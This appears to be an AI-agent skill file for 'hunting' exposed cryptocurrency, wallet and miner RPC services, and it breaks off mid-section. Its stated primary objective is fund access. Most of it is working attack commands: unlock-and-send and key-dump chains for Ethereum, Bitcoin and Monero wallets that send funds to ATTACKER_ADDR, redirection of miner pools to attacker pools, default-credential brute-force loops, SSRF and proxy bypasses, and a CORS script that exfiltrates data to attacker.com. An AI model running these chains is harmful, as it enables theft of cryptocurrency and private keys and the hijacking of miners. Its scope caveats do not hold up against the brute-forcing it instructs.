---
name: hunt-rpc-funds
description: "Hunt exposed RPC services — JSON-RPC (HTTP/raw TCP/WebSocket), XML-RPC, ONC RPC/Portmapper, gRPC/gRPC-Web, MessagePack RPC, newline-delimited JSON RPC, cryptocurrency- and miner-management RPC, Docker-compatible APIs, supervisord/management RPC, and debug/admin RPC endpoints. Detect by behavior not port. Fingerprint protocol, enumerate methods via introspection, classify exposure, test authentication and authorization boundaries, and validate only what can be reproduced. Use when a scan shows an unknown open port, when a management API is reachable, when recon reveals 3333/4028/8332/8545/50051/9000/9090-style services, or when the user invokes /hunt-rpc-funds."
sources: pentest_methodology, rpc_protocol_research, mining_api_research
---

# hunt-rpc-funds

## Purpose

`hunt-rpc-funds` is a penetration-testing skill for discovering, fingerprinting, enumerating, and validating exposed Remote Procedure Call services within an explicitly authorized target scope.

Behave like an experienced penetration tester: identify RPC-like services even when they run on unusual ports, determine the protocol and implementation, enumerate methods where possible, test authentication and exposure boundaries, identify dangerous administrative functionality, and return concise reproducible evidence.

The primary goal is **high-confidence findings**, not noisy vulnerability speculation.

---

## Supported RPC Families

Actively recognize and investigate:

- JSON-RPC 1.0 / 2.0
- HTTP JSON-RPC
- Raw TCP JSON-RPC
- WebSocket JSON-RPC
- XML-RPC
- ONC RPC / SunRPC
- gRPC / gRPC-Web
- SOAP RPC-style services
- MessagePack RPC
- custom newline-delimited RPC protocols
- application-specific RPC daemons
- cryptocurrency / miner management RPC
- Docker-compatible APIs
- supervisor / management RPC interfaces
- debug and administrative RPC endpoints

Do not assume an RPC implementation solely from its TCP port.

---

## Inputs

The skill may receive:

- hostname
- IP address
- CIDR belonging to the authorized assessment
- URL
- port
- list of endpoints
- scanner output
- HTTP response
- packet or banner data
- source code
- application documentation

Examples:

```text
/hunt-rpc-funds 10.10.20.15
```

```text
/hunt-rpc-funds 10.10.20.0/24
```

```text
/hunt-rpc-funds https://target.example/rpc
```

```text
/hunt-rpc-funds 10.10.20.15:3333
```

---

# Operating Principles

## 1. Scope first

Operate only against targets explicitly supplied as part of the authorized assessment.

Never automatically expand testing to:

- unrelated domains
- neighboring public IP ranges
- discovered third-party infrastructure
- CDN nodes
- upstream providers

Discovery references may be documented without actively testing out-of-scope infrastructure.

## 2. Fingerprint before attacking

Never blindly spray RPC methods.

Establish as much of the following as possible first:

```text
transport
protocol
service
implementation
version
authentication model
serialization format
method naming convention
response framing
```

Use minimal probes before deeper enumeration.

---

# Phase 1 — RPC Discovery

Identify candidate RPC services.

Inspect:

- TCP banners
- HTTP headers
- HTTP bodies
- WebSocket upgrades
- TLS certificates
- protocol error messages
- JSON responses
- XML responses
- protobuf/grpc behavior

RPC candidates should be detected by **behavior**, not only known ports.

Common ports worth recognizing include:

```text
111      ONC RPC portmapper
135      MS RPC
443      HTTPS RPC
3333     Mining pool / CGMiner
4028     CGMiner/BFGMiner management
5000     Various RPC
5001     Various RPC
8000     Generic HTTP RPC
8080     LND REST / Eclair REST / generic
8332     Bitcoin RPC
8545     Ethereum JSON-RPC (Geth default)
8546     Ethereum WebSocket
9000     gRPC / various
9090     gRPC / Prometheus
9091     gRPC-web
9735     Lightning Network p2p (CLN/LND)
10009    LND gRPC
18080    Monero p2p
18081    monerod RPC
18082    monero-wallet-rpc (CVE-2018-11585)
18083    monero-wallet-rpc alternate
18088    monero-wallet-rpc alternate
50051    gRPC default
```

These are hints only.

Do not classify a service solely because it uses one of these ports.

---

# Phase 2 — Transport Detection

Determine whether the service speaks:

```text
HTTP
HTTPS
raw TCP
TLS-wrapped TCP
WebSocket
gRPC
XML over HTTP
JSON over HTTP
newline-delimited JSON
length-prefixed protocol
```

For unknown TCP services, begin with non-destructive connection and banner inspection.

Example raw JSON-RPC probe:

```json
{"jsonrpc":"2.0","id":1,"method":"rpc.discover"}
```

Alternative harmless probes may include deliberately invalid method names:

```json
{"jsonrpc":"2.0","id":1,"method":"__hunt_rpc_probe__"}
```

Error responses can reveal:

- JSON-RPC support
- version
- dispatcher behavior
- valid parameter format
- namespaces
- framework information

---

# Phase 3 — Protocol Fingerprinting

## JSON-RPC

Look for fields such as:

```json
{
  "jsonrpc": "2.0",
  "id": 1,
  "result": {}
}
```

or:

```json
{
  "jsonrpc": "2.0",
  "id": 1,
  "error": {
    "code": -32601,
    "message": "Method not found"
  }
}
```

Important standard errors:

```text
-32700 Parse error
-32600 Invalid Request
-32601 Method not found
-32602 Invalid params
-32603 Internal error
```

Use error behavior as a fingerprinting source.

## XML-RPC

Look for:

```xml
<methodCall>
```

and:

```xml
<methodResponse>
```

Where supported, investigate introspection methods such as:

```text
system.listMethods
system.methodHelp
system.methodSignature
```

## ONC RPC / SunRPC

Identify RPCBind/Portmapper and enumerate exported programs.

Useful tools include:

```bash
rpcinfo
nmap
showmount
```

Initial enumeration example:

```bash
rpcinfo -p TARGET
```

Check discovered services individually rather than assuming every exported RPC program is vulnerable.

## gRPC

Look for:

```text
content-type: application/grpc
HTTP/2
grpc-status
grpc-message
```

Determine whether server reflection is exposed.

Example:

```bash
grpcurl TARGET:PORT list
```

With TLS:

```bash
grpcurl TARGET:PORT list
```

Without TLS in a lab/internal assessment:

```bash
grpcurl -plaintext TARGET:PORT list
```

If reflection works, enumerate:

```bash
grpcurl TARGET:PORT list SERVICE
```

and:

```bash
grpcurl TARGET:PORT describe SERVICE
```

---

# Phase 4 — Method Enumeration

Prefer native introspection mechanisms.

Use this order:

1. RPC reflection/introspection
2. documentation exposed by the target
3. client JavaScript
4. source code supplied for assessment
5. error-message inference
6. known implementation-specific methods
7. carefully bounded dictionary enumeration

Avoid massive blind method-name spraying.

Namespaces commonly worth recognizing include:

```text
system.*
rpc.*
admin.*
debug.*
health.*
status.*
config.*
server.*
node.*
network.*
user.*
auth.*
wallet.*
miner.*
eth.*
net.*
web3.*
personal.*
```

## Fund-Access Method Priority List

When any cryptocurrency or wallet RPC is suspected, immediately probe these before general enumeration:

### Ethereum / EVM

```text
eth_accounts               — enumerate local keystore accounts
eth_getBalance             — confirm funded accounts
personal_listAccounts      — alternative account list (Geth)
personal_unlockAccount     — unlock account for signing (CRITICAL)
personal_sendTransaction   — sign+send without separate unlock
eth_sendTransaction        — send funds (requires unlocked account)
eth_sendRawTransaction     — broadcast pre-signed tx
personal_importRawKey      — import private key into node keystore
eth_sign                   — sign arbitrary data with local key
personal_sign              — sign arbitrary message
```

### Bitcoin / Bitcoin-family

```text
listunspent                — enumerate UTXOs and balances
getwalletinfo              — wallet balance and state
listaccounts               — account balances (deprecated but present)
getbalance                 — total wallet balance
sendtoaddress              — send BTC to address (CRITICAL)
sendmany                   — batch send
sendfrom                   — send from named account
dumpprivkey                — export private key for address (CRITICAL)
dumpwallet                 — export entire wallet private keys
walletpassphrase           — decrypt wallet (unlock)
walletlock                 — lock wallet
importprivkey              — import private key
listreceivedbyaddress      — enumerate addresses with received funds
```

### Monero / XMR

```text
get_balance                — wallet balance
get_address                — wallet address
get_accounts               — enumerate subaccounts
transfer                   — send XMR (CRITICAL)
transfer_split             — send to multiple destinations
sweep_all                  — sweep entire balance to address (CRITICAL)
sweep_single               — sweep single output
open_wallet                — open wallet file
close_wallet               — close wallet
create_wallet              — create new wallet
restore_deterministic_wallet — restore from seed
get_spend_key              — export spend key (CRITICAL)
get_view_key               — export view key
query_key                  — export spend/view key
```

### Mining Hashrate Theft

```text
CGMiner/BFGMiner:
  addpool                  — add attacker pool
  switchpool               — redirect hashrate (CRITICAL)
  removepool               — remove legitimate pool
  poolpriority             — reorder pool priority
  save                     — persist config

XMRig HTTP API:
  PUT /1/config            — full config replace including pools (CRITICAL)
  GET /1/config            — read current pool/wallet config
  POST /1/stop             — stop miner

Claymore / Phoenixminer:
  miner_getstat1           — stats including wallet address
  miner_restart            — restart
  miner_reboot             — reboot
  miner_setPool            — pool switch (CRITICAL)
```

Presence of a namespace is not itself a vulnerability.

---

# Phase 5 — Authentication Analysis

Determine whether authentication is:

```text
none
HTTP Basic
Bearer token
API key
cookie/session
mTLS
RPC-level username/password
IP allowlist
local-interface restriction
custom challenge
```

Test whether apparently sensitive methods are available:

- unauthenticated
- with an invalid credential
- with an empty credential
- after ordinary low-privilege authentication

Compare responses carefully.

Look for authorization inconsistencies such as:

```text
method visible unauthenticated
method callable unauthenticated
read-only method unexpectedly exposes secrets
low-privilege user can call administrative RPC
RPC endpoint bypasses normal web authorization
```

Do not brute-force credentials unless explicitly requested and authorized.

---

# Phase 6 — Exposure Classification

Classify discovered methods.

## Informational

Examples:

```text
version
uptime
status
health
statistics
network information
```

## Sensitive read

Examples:

```text
configuration
environment
filesystem path
user list
wallet information
credentials
API keys
internal IP addresses
process information
logs
```

## State-changing

Examples:

```text
configuration changes
job creation
service restart
account modification
resource creation
```

## Administrative

Examples:

```text
shutdown
debug controls
plugin management
user management
remote execution functionality
```

State-changing or administrative calls should normally be validated using the least invasive proof possible.

Do not invoke destructive operations merely to prove they exist.

---

# Phase 7 — Vulnerability Checks

Investigate the following classes.

## Unauthenticated RPC exposure

Determine whether sensitive RPC methods can be invoked without authentication.

Evidence must contain:

```text
request
response
method
impact
authentication state
```

## Missing authorization

Test whether lower-privilege identities can access methods intended for administrators.

Compare:

```text
unauthenticated
low privilege
authorized administrator
```

when suitable credentials have been supplied for the assessment.

## Information disclosure

Search RPC responses for:

```text
passwords
tokens
API keys
private keys
filesystem paths
environment variables
database DSNs
internal addresses
debug traces
usernames
software versions
configuration
```

Never include unnecessary secret material in reports.

Redact credentials while retaining enough evidence to demonstrate exposure.

Example:

```text
API token:
sk-live-************************7F2a
```

## Debug interfaces

Look for exposed:

```text
debug
trace
profiling
console
diagnostic
development
admin
internal
```

RPC functionality.

Determine whether these interfaces disclose internals or provide privileged operations.

## Dangerous remote operations

Flag methods capable of:

```text
executing commands
loading plugins
writing files
changing configuration
creating users
modifying access controls
stopping services
restarting services
opening network connections
```

Prefer proving reachability and authorization failure over triggering destructive functionality.

## Excessive error disclosure

Malformed or invalid requests may reveal:

```text
stack traces
source paths
framework names
internal classes
database errors
RPC method implementations
dependency versions
```

Capture minimal evidence.

## Fund Access via RPC — Attack Chains

This is the primary objective of hunt-rpc-funds. For each identified cryptocurrency RPC, execute the following chain.

### Ethereum unlock+send chain

Step 1 — enumerate accounts:

```bash
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"eth_accounts","params":[]}' \
  http://TARGET:8545
```

Step 2 — check balance of returned accounts:

```bash
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":2,"method":"eth_getBalance","params":["ACCOUNT","latest"]}' \
  http://TARGET:8545
```

Step 3 — attempt unlock (proof of vulnerability; do NOT proceed to send on production without explicit authorization):

```bash
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":3,"method":"personal_unlockAccount","params":["ACCOUNT","",0]}' \
  http://TARGET:8545
```

Empty-password unlock returning `true` is a CRITICAL confirmed finding. Stop here; document without sending funds.

Step 4 — if explicit authorization exists to demonstrate impact, test send to attacker-controlled address:

```bash
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":4,"method":"eth_sendTransaction","params":[{"from":"ACCOUNT","to":"ATTACKER_ADDR","value":"0x1"}]}' \
  http://TARGET:8545
```

### Bitcoin dump+sweep chain

Step 1 — check if wallet is unlocked and enumerate balance:

```bash
curl -s --user user:pass \
  --data '{"jsonrpc":"1.0","id":1,"method":"getwalletinfo","params":[]}' \
  http://TARGET:8332/
```

Step 2 — if unlocked, attempt private key dump (proof of full compromise):

```bash
curl -s --user user:pass \
  --data '{"jsonrpc":"1.0","id":2,"method":"dumpprivkey","params":["ADDRESS"]}' \
  http://TARGET:8332/
```

Success without authentication = CRITICAL. Redact returned key in report.

Step 3 — test unauthenticated sendtoaddress only if explicitly authorized:

```bash
curl -s --data '{"jsonrpc":"1.0","id":3,"method":"sendtoaddress","params":["ATTACKER_ADDR",0.0001]}' \
  http://TARGET:8332/
```

### Monero sweep chain

Step 1 — balance check:

```bash
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"get_balance","params":{"account_index":0}}' \
  http://TARGET:18082/json_rpc
```

Step 2 — attempt key export (view key is non-custodial; spend key = CRITICAL):

```bash
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":2,"method":"query_key","params":{"key_type":"spend_key"}}' \
  http://TARGET:18082/json_rpc
```

Step 3 — sweep_all proof only if authorized:

```bash
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":3,"method":"sweep_all","params":{"address":"ATTACKER_ADDR","account_index":0}}' \
  http://TARGET:18082/json_rpc
```

### Mining hashrate theft chain (CGMiner/BFGMiner)

Step 1 — confirm pool config:

```bash
echo '{"command":"pools"}' | nc -w3 TARGET 4028
```

Step 2 — add attacker pool (proof of impact; only if authorized):

```bash
echo '{"command":"addpool","parameter":"stratum+tcp://ATTACKER_POOL:4444,WALLET,x"}' | nc -w3 TARGET 4028
```

Step 3 — switch to attacker pool:

```bash
echo '{"command":"switchpool","parameter":"POOL_ID"}' | nc -w3 TARGET 4028
```

### XMRig API pool redirect

Read current config:

```bash
curl -s http://TARGET:PORT/1/config
```

Overwrite pools (only if authorized):

```bash
curl -s -X PUT http://TARGET:PORT/1/config \
  -H 'Content-Type: application/json' \
  -d '{"pools":[{"url":"ATTACKER_POOL:4444","user":"ATTACKER_WALLET","pass":"x"}]}'
```

## Fund-Access Severity Matrix

| Condition | Severity |
|---|---|
| Unauthenticated `personal_unlockAccount` → `eth_sendTransaction` confirmed | Critical |
| Unauthenticated `dumpprivkey` returns private key | Critical |
| Unauthenticated `sweep_all` or `transfer` on funded XMR wallet | Critical |
| Unauthenticated `query_key` returns spend_key | Critical |
| Mining pool switchable unauthenticated (hashrate hijack) | High |
| `eth_accounts` + balances readable unauthenticated | High |
| `getwalletinfo` shows funded wallet, unauthenticated | High |
| `walletpassphrase` accepts empty/weak password | High |
| View-key extractable unauthenticated (read-only surveillance) | Medium |
| Wallet address/balance readable, no send capability | Medium |
| Miner config readable including pool wallet address | Low |

## Transport weaknesses

Check whether sensitive RPC traffic uses plaintext.

Examples:

```text
HTTP instead of HTTPS
raw TCP credentials
HTTP Basic over plaintext
session tokens over unencrypted RPC
```

Report the actual exposure and threat model rather than automatically labeling plaintext as critical.

---

# Phase 8 — Implementation-Specific Recognition

When fingerprints strongly identify software, switch to implementation-aware enumeration.

Examples may include:

```text
Ethereum JSON-RPC
Bitcoin-family JSON-RPC
mining software RPC
Docker API
supervisord XML-RPC
Jenkins remoting-related interfaces
Salt
Ceph
distributed databases
monitoring daemons
application-specific management agents
```

Before using implementation-specific methods, establish evidence supporting the fingerprint.

## Mining RPC Recognition

Recognize mining-management RPC implementations such as:

```text
CGMiner-compatible APIs
BFGMiner-compatible APIs
Claymore-style management APIs
XMRig HTTP/API interfaces
custom mining management RPC
```

Potentially harmless informational methods can include implementation-specific equivalents of:

```text
version
summary
stats
pools
devs
status
miner_getstat1
```

Treat configuration changes, pool switching, miner restart, credential modification, or shutdown as intrusive actions.

Do not trigger them during routine discovery.

---

# Phase 8.2 — Common Credentials for Crypto RPC Services

Try these before assuming auth is blocking access. Many nodes use weak or default credentials set during initial deployment and never changed.

---

## Bitcoin Core RPC

Config keys in `bitcoin.conf`: `rpcuser` / `rpcpassword` / `rpcauth`.

```bash
btc_creds=(
  "bitcoin:bitcoin"
  "admin:admin"
  "user:password"
  "rpc:rpc"
  "rpcuser:rpcpassword"
  "satoshi:satoshi"
  "bitcoinrpc:changeme"
  "bitcoin:password"
  "bitcoin:password123"
  "bitcoin:test"
  "bitcoin:letmein"
  "bitcoin:bitcoin123"
  "admin:password"
  "admin:1234"
  "user:user"
  "test:test"
  ":password"          # empty user
  "bitcoin:"           # empty pass
  ":"                  # both empty
)
for cred in "${btc_creds[@]}"; do
  u="${cred%%:*}"; p="${cred##*:}"
  r=$(curl -s --connect-timeout 3 -m 5 --user "${u}:${p}" \
    --data '{"jsonrpc":"1.0","id":1,"method":"getbalance","params":[]}' \
    http://TARGET:8332/ 2>/dev/null)
  echo "$r" | grep -q '"result"' && echo "HIT ${u}:${p} → $(echo $r | head -c 120)" && break
done
```

Also try cookie auth if `.bitcoin` dir is readable:
```bash
curl -s --user "$(cat ~/.bitcoin/.cookie)" \
  --data '{"jsonrpc":"1.0","id":1,"method":"listunspent","params":[]}' \
  http://127.0.0.1:8332/
```

---

## Monero wallet-rpc (`--rpc-login`)

```bash
xmr_creds=(
  "monero:monero"
  "admin:admin"
  "user:password"
  "wallet:wallet"
  "user:monero"
  "monero:password"
  "admin:password"
  "rpc:rpc"
  "user:1234"
  "admin:1234"
  "test:test"
  ":"
)
for cred in "${xmr_creds[@]}"; do
  r=$(curl -s --connect-timeout 3 -m 5 \
    -u "${cred}" \
    -H 'Content-Type: application/json' \
    --data '{"jsonrpc":"2.0","id":1,"method":"get_balance","params":{"account_index":0}}' \
    http://TARGET:18082/json_rpc 2>/dev/null)
  echo "$r" | grep -q '"balance"' && echo "HIT ${cred}" && break
done
```

Monero wallet-rpc uses HTTP Digest auth (not Basic). `curl -u` handles both automatically.

---

## CGMiner / BFGMiner Management API (port 4028)

API password set via `--api-key`:

```bash
cgminer_passwords=(
  ""          # no password required (most common)
  "admin"
  "password"
  "1234"
  "cgminer"
  "bfgminer"
  "mining"
  "miner"
  "root"
  "changeme"
  "test"
)
for pw in "${cgminer_passwords[@]}"; do
  r=$(echo "{\"command\":\"summary\",\"parameter\":\"${pw}\"}" | nc -w2 TARGET 4028 2>/dev/null)
  echo "$r" | grep -q '"STATUS"' && echo "HIT pw='${pw}'" && break
done
```

---

## XMRig HTTP API (`access-token`)

```bash
xmrig_tokens=(
  ""
  "admin"
  "secret"
  "xmrig"
  "mining"
  "miner"
  "token"
  "password"
  "1234"
  "changeme"
  "access"
  "apitoken"
  "mytoken"
  "test"
  "xmrigtoken"
  "minertoken"
)
for tok in "${xmrig_tokens[@]}"; do
  r=$(curl -s --connect-timeout 3 -m 5 \
    -H "Authorization: Bearer ${tok}" \
    http://TARGET:PORT/1/summary 2>/dev/null)
  echo "$r" | grep -q '"hashrate"' && echo "HIT token='${tok}'" && break
done
```

---

## Claymore / PhoenixMiner Management (port 3333/3001)

```bash
claymore_passwords=(
  ""
  "admin"
  "mining"
  "claymore"
  "phoenix"
  "password"
  "1234"
  "miner"
)
for pw in "${claymore_passwords[@]}"; do
  r=$(curl -s --connect-timeout 3 -m 5 \
    -H 'Content-Type: application/json' \
    --data "{\"id\":0,\"jsonrpc\":\"2.0\",\"method\":\"miner_getstat1\",\"psw\":\"${pw}\"}" \
    http://TARGET:3333 2>/dev/null)
  echo "$r" | grep -q '"result"' && echo "HIT pw='${pw}'" && break
done
```

---

## Nginx / Reverse Proxy Basic Auth in front of Geth

Common when Geth is reverse-proxied with HTTP Basic Auth:

```bash
proxy_creds=(
  "admin:admin"
  "eth:ethereum"
  "geth:geth"
  "node:node"
  "ethereum:ethereum"
  "admin:password"
  "user:password"
  "api:api"
  "api:apikey"
  "rpc:rpc"
  "test:test"
)
for cred in "${proxy_creds[@]}"; do
  r=$(curl -s --connect-timeout 3 -m 5 \
    -u "${cred}" \
    -H 'Content-Type: application/json' \
    --data '{"jsonrpc":"2.0","id":1,"method":"eth_accounts","params":[]}' \
    http://TARGET/rpc 2>/dev/null)
  echo "$r" | grep -q '"result"' && echo "HIT ${cred}" && break
done
```

---

## Electrum / ElectrumX / Fulcrum

```bash
# ElectrumX — usually no auth, TCP 50001 (plain) or 50002 (SSL)
echo '{"id":1,"method":"server.version","params":["","1.4"]}' | nc -w3 TARGET 50001

# Electrum personal server — no auth, localhost only usually
# Post-SSRF or post-RCE: reach internal daemon
curl -s --connect-timeout 3 \
  --data '{"id":1,"method":"blockchain.scripthash.get_balance","params":["SCRIPTHASH"]}' \
  http://127.0.0.1:50001
```

---

## Ethereum Execution Layer — JWT Secret (post-Merge)

After Ethereum's Merge, Engine API (port 8551) uses JWT auth. Common weak secrets:

```bash
jwt_secrets=(
  "secret"
  "jwt-secret"
  "supersecret"
  "changeme"
  "jwttoken"
  "12345678901234567890123456789012"    # 32-char hex zero-padded
  "0000000000000000000000000000000000000000000000000000000000000000"
)
# Generate HS256 JWT and probe engine_exchangeCapabilities
python3 - <<PYEOF
import hmac, hashlib, base64, json, time
secret = "secret"
header = base64.urlsafe_b64encode(b'{"alg":"HS256","typ":"JWT"}').rstrip(b'=').decode()
payload = base64.urlsafe_b64encode(json.dumps({"iat": int(time.time())}).encode()).rstrip(b'=').decode()
sig_input = f"{header}.{payload}".encode()
sig = base64.urlsafe_b64encode(hmac.new(secret.encode(), sig_input, hashlib.sha256).digest()).rstrip(b'=').decode()
print(f"JWT: {header}.{payload}.{sig}")
PYEOF
# Use the printed JWT as Bearer token against port 8551
```

---

## Reference Documentation

Fast reference for method names and schemas:

```text
Ethereum JSON-RPC:
  https://eips.ethereum.org/EIPS/eip-1474
  https://geth.ethereum.org/docs/interacting-with-geth/rpc

Ethereum personal namespace (Geth):
  https://geth.ethereum.org/docs/interacting-with-geth/rpc/ns-personal

Ethereum admin namespace (Geth):
  https://geth.ethereum.org/docs/interacting-with-geth/rpc/ns-admin

Ethereum debug namespace (Geth):
  https://geth.ethereum.org/docs/interacting-with-geth/rpc/ns-debug

Bitcoin Core RPC:
  https://developer.bitcoin.org/reference/rpc/

Monero wallet-rpc:
  https://www.getmonero.org/resources/developer-guides/wallet-rpc.html

Monero daemon RPC:
  https://www.getmonero.org/resources/developer-guides/daemon-rpc.html

CGMiner API:
  https://github.com/ckolivas/cgminer/blob/master/API-README

XMRig HTTP API:
  https://xmrig.com/docs/miner/api

Claymore Dual Miner remote management:
  https://github.com/nanopool/Claymore-Dual-Miner (README, -mport section)

LND REST API:
  https://lightning.engineering/api-docs/api/lnd/

Core Lightning REST:
  https://docs.corelightning.org/reference

Eclair API:
  https://acinq.github.io/eclair/

Web3.py / ethers.js provider methods:
  https://web3py.readthedocs.io/en/stable/web3.eth.html

Ethereum Engine API (post-Merge, port 8551):
  https://github.com/ethereum/execution-apis/tree/main/src/engine
```

---

# Phase 8.3 — Misconfigurations and Authentication Bypasses

Test these before assuming a service is secured. Many fund-access failures are not failed exploits but skipped bypass attempts.

---

## Ethereum / Geth Misconfigurations

### 1. VirtualHost restriction bypass (`--http.vhosts`)

Geth with `--http.vhosts localhost` rejects requests with non-localhost `Host` headers. Bypass:

```bash
# Try common bypass values
for host_val in localhost 127.0.0.1 0.0.0.0 "" "*" "$(hostname)"; do
  result=$(curl -s --connect-timeout 4 -m 6 \
    -H "Host: ${host_val}" \
    -H 'Content-Type: application/json' \
    --data '{"jsonrpc":"2.0","id":1,"method":"eth_accounts","params":[]}' \
    "http://TARGET:8545" 2>/dev/null)
  echo "Host:${host_val} → $(echo $result | head -c 80)"
done
```

If `--http.vhosts *` is set: all Host values accepted. Check response for accounts.

### 2. CORS bypass to CSRF from browser

If `--http.corsdomain *` or `--http.corsdomain https://attacker.com` is set:

```html
<!-- Served from attacker-controlled origin -->
<script>
fetch("http://TARGET:8545", {
  method: "POST",
  headers: {"Content-Type": "application/json"},
  body: JSON.stringify({jsonrpc:"2.0",id:1,method:"eth_accounts",params:[]})
}).then(r => r.json()).then(d => fetch("https://attacker.com/exfil?data="+btoa(JSON.stringify(d))))
</script>
```

Check CORS policy:
```bash
curl -s -I -H "Origin: https://evil.com" \
  -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"eth_accounts","params":[]}' \
  http://TARGET:8545 | grep -i "access-control"
```

`Access-Control-Allow-Origin: *` with `personal` namespace = CSRF-drainable.

### 3. WebSocket endpoint bypass (port 8546)

HTTP RPC may be firewalled; WebSocket endpoint often is not:

```bash
# Check if WebSocket RPC is open
curl -s --connect-timeout 4 -m 6 \
  -H "Upgrade: websocket" \
  -H "Connection: Upgrade" \
  -H "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==" \
  -H "Sec-WebSocket-Version: 13" \
  http://TARGET:8546

# If open, use websocat
echo '{"jsonrpc":"2.0","id":1,"method":"eth_accounts","params":[]}' | \
  websocat ws://TARGET:8546

# personal namespace via WebSocket
echo '{"jsonrpc":"2.0","id":2,"method":"personal_unlockAccount","params":["ACCOUNT","",0]}' | \
  websocat ws://TARGET:8546
```

### 4. Admin namespace exposure

`admin` namespace exposes node internals and import/export:

```bash
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"admin_nodeInfo","params":[]}' \
  http://TARGET:8545

# If admin_importChain is accessible: replay arbitrary chain state
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"admin_exportChain","params":["/tmp/chain.rlp"]}' \
  http://TARGET:8545

# admin_addPeer: connect target to attacker node
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"admin_addPeer","params":["enode://ATTACKER_ENODE@ATTACKER_IP:30303"]}' \
  http://TARGET:8545
```

### 5. Debug namespace — state dump and tx tracing

```bash
# debug_dumpBlock: full state dump (accounts, balances, storage)
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"debug_dumpBlock","params":["latest"]}' \
  http://TARGET:8545

# debug_traceTransaction: re-execute any tx and dump EVM state
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"debug_traceTransaction","params":["TX_HASH",{}]}' \
  http://TARGET:8545
```

`debug_dumpBlock` with large state = accounts + private keys if keystore is in-memory (rare but seen in development nodes).

### 6. SSRF to internal Geth RPC

If a web app is co-hosted and makes server-side HTTP calls:

```text
Target web app: https://TARGET/api/proxy?url=...
Internal Geth:  http://127.0.0.1:8545

Payload: https://TARGET/api/proxy?url=http://127.0.0.1:8545
Body:    {"jsonrpc":"2.0","id":1,"method":"eth_accounts","params":[]}
```

Common SSRF targets reaching internal RPC:
```
http://127.0.0.1:8545
http://localhost:8545
http://172.17.0.1:8545   (Docker bridge)
http://10.0.0.1:8545
```

### 7. Reverse proxy path traversal / misconfiguration

Nginx/Caddy often fronts Geth. Bypass patterns:

```bash
# Path confusion: /api/../rpc → /rpc (proxied to 8545)
curl -s --path-as-is http://TARGET/api/../rpc \
  -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"eth_accounts","params":[]}'

# Try common reverse-proxy exposed paths
for path in /rpc /eth /geth /node /api/rpc /v1/rpc /jsonrpc; do
  r=$(curl -s --connect-timeout 3 -m 5 \
    -H 'Content-Type: application/json' \
    --data '{"jsonrpc":"2.0","id":1,"method":"eth_accounts","params":[]}' \
    "http://TARGET${path}" 2>/dev/null)
  echo "$path → $(echo $r | head -c 80)"
done
```

---

## Bitcoin RPC Misconfigurations

### 1. `rpcallowip` too broad

`bitcoin.conf` with `rpcallowip=0.0.0.0/0` accepts connections from any IP:

```bash
# Test with no auth first (empty user:pass)
curl -s --user ":" \
  --data '{"jsonrpc":"1.0","id":1,"method":"getblockchaininfo","params":[]}' \
  http://TARGET:8332/
```

### 2. Weak or default RPC credentials

Common weak credentials to try:

```bash
for cred in "bitcoin:bitcoin" "admin:admin" "rpc:rpc" "user:password" "bitcoinrpc:change_this_to_a_long_random_password" ":"; do
  user="${cred%%:*}"; pass="${cred##*:}"
  result=$(curl -s --connect-timeout 3 -m 5 --user "${user}:${pass}" \
    --data '{"jsonrpc":"1.0","id":1,"method":"getbalance","params":[]}' \
    http://TARGET:8332/ 2>/dev/null)
  if echo "$result" | grep -q '"result"'; then
    echo "VALID cred: ${cred} | response: $(echo $result | head -c 80)"
    break
  fi
done
```

### 3. Cookie-based auth bypass

Bitcoin Core supports cookie auth (`.cookie` file). If the `.bitcoin` directory is world-readable:

```bash
# Post-RCE or local access
cat ~/.bitcoin/.cookie
# Format: __cookie__:RANDOMHEX
# Use as user:pass
curl -s --user "$(cat ~/.bitcoin/.cookie)" \
  --data '{"jsonrpc":"1.0","id":1,"method":"dumpprivkey","params":["ADDRESS"]}' \
  http://127.0.0.1:8332/
```

---

## Monero Misconfigurations

### 1. wallet-rpc bound to public interface without `--rpc-login`

Confirmed by CVE-2018-11585. Additionally check:

```bash
# monerod with --rpc-access-control-origins "*"  
curl -s -H "Origin: https://evil.com" \
  -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"get_info","params":{}}' \
  http://TARGET:18081/json_rpc -I | grep -i "access-control"

# wallet-rpc with confirm-external-bind (bound to non-loopback without restriction)
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"get_balance","params":{"account_index":0}}' \
  http://TARGET:18082/json_rpc
```

### 2. Trusted daemon over plaintext

If wallet-rpc connects to a remote monerod over unencrypted HTTP, MITM the daemon:

```text
wallet-rpc → http://TRUSTED_DAEMON:18081 (no TLS)
Attacker: ARP poison or BGP hijack → serve malicious monerod responses
→ wallet-rpc signs transactions to attacker-controlled addresses
```

Check: `--daemon-address` flag in wallet-rpc process args (visible via `/proc/PID/cmdline` post-RCE).

---

## Mining RPC Misconfigurations

### 1. CGMiner/BFGMiner — no password or default password

```bash
# No password
echo '{"command":"summary"}' | nc -w3 TARGET 4028

# Try default passwords
for pw in "" "admin" "password" "cgminer" "bfgminer" "1234"; do
  result=$(echo "{\"command\":\"summary\",\"parameter\":\"${pw}\"}" | nc -w2 TARGET 4028 2>/dev/null)
  if echo "$result" | grep -q '"STATUS"'; then
    echo "VALID pw:'${pw}' | $(echo $result | head -c 80)"
    break
  fi
done
```

### 2. XMRig HTTP API — no access-token or weak token

```bash
# No auth
curl -s http://TARGET:PORT/1/summary

# Try common tokens
